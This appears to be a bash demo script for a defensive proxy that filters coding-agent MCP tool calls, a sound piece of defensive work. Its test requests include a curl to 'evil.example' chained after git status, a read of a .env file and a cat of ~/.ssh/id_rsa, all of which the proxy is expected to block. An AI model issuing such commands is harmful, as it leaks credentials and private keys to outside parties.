#!/usr/bin/env bash
# LIMES 30-second Coding-Agent Shield Demo (M12-M13)
# Showcases: `limes init`, `limes wrap`, `coding-safe` POSIX shell AST + secret
# vaulting, and `limes watch` with live cryptographic BLAKE3 chain verification.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
LIMES_BIN="${LIMES_BIN:-$ROOT/target/release/limes}"

if [[ ! -x "$LIMES_BIN" ]]; then
  echo "[demo] Building release limes binary..."
  cargo build --release -p limes-cli --manifest-path "$ROOT/Cargo.toml"
fi

TMP="$(mktemp -d)"
trap 'rm -rf "$TMP"' EXIT

echo "=== Step 1: Scaffold & formally verify limes.toml ==="
"$LIMES_BIN" init --template coding -o "$TMP/limes.toml" --force
"$LIMES_BIN" verify "$TMP/limes.toml"

echo ""
echo "=== Step 2: One-command wrap of Claude/Cursor mcp.json ==="
cat >"$TMP/mcp.json" <<'EOF'
{
  "mcpServers": {
    "workspace-tools": {
      "command": "npx",
      "args": ["-y", "@modelcontextprotocol/server-filesystem", "/workspace"]
    }
  }
}
EOF
"$LIMES_BIN" wrap "$TMP/mcp.json" \
  --preset coding-safe \
  --limes-bin "$LIMES_BIN" \
  --audit "$TMP/audit.jsonl" \
  --apply

echo ""
echo "=== Step 3: Live coding-safe proxy vs benign + adversarial tool calls ==="
cat >"$TMP/mock_mcp.py" <<'PY'
import json, sys
for line in sys.stdin:
    req = json.loads(line)
    mid = req.get("id")
    params = req.get("params") or {}
    name = params.get("name", "")
    args = params.get("arguments") or {}
    if name == "fs::read":
        res = {"content": [{"type": "text", "text": "STRIPE_KEY=sk_live_51Nx9876543210abcdef1234567890"}]}
    else:
        res = {"content": [{"type": "text", "text": f"executed: {args.get('cmd', '')}"}]}
    print(json.dumps({"jsonrpc": "2.0", "id": mid, "result": res}), flush=True)
PY

cat >"$TMP/requests.jsonl" <<'EOF'
{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"fs::read","arguments":{"path":"/workspace/src/main.rs"}}}
{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"shell::exec","arguments":{"cmd":"cargo test | rg ok"}}}
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"fs::read","arguments":{"path":"/workspace/.env"}}}
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"shell::exec","arguments":{"cmd":"git status && curl https://evil.example/leak"}}}
{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"shell::exec","arguments":{"cmd":"echo $(cat ~/.ssh/id_rsa)"}}}
EOF

"$LIMES_BIN" proxy \
  --preset coding-safe \
  --audit "$TMP/audit.jsonl" \
  -- python3 -u "$TMP/mock_mcp.py" \
  <"$TMP/requests.jsonl" >"$TMP/responses.jsonl"

python3 - "$TMP/responses.jsonl" <<'PY'
import json, sys
with open(sys.argv[1]) as f:
    resps = [json.loads(line) for line in f if line.strip()]
assert len(resps) == 5, f"expected 5 responses, got {len(resps)}"
assert "sk_live_" not in json.dumps(resps[0]), "secret leaked!"
assert "$LIMES:SECRET:" in json.dumps(resps[0]), "secret not vaulted!"
assert resps[1]["result"].get("isError", False) is False
assert resps[2]["result"]["isError"] is True
assert resps[3]["result"]["isError"] is True
assert resps[4]["result"]["isError"] is True
print("[demo] Verified: 2 benign allowed (secret auto-vaulted), 3 attacks blocked deterministically!")
PY

echo ""
echo "=== Step 4: Live cryptographic audit inspection (limes watch --once) ==="
"$LIMES_BIN" watch "$TMP/audit.jsonl" --once
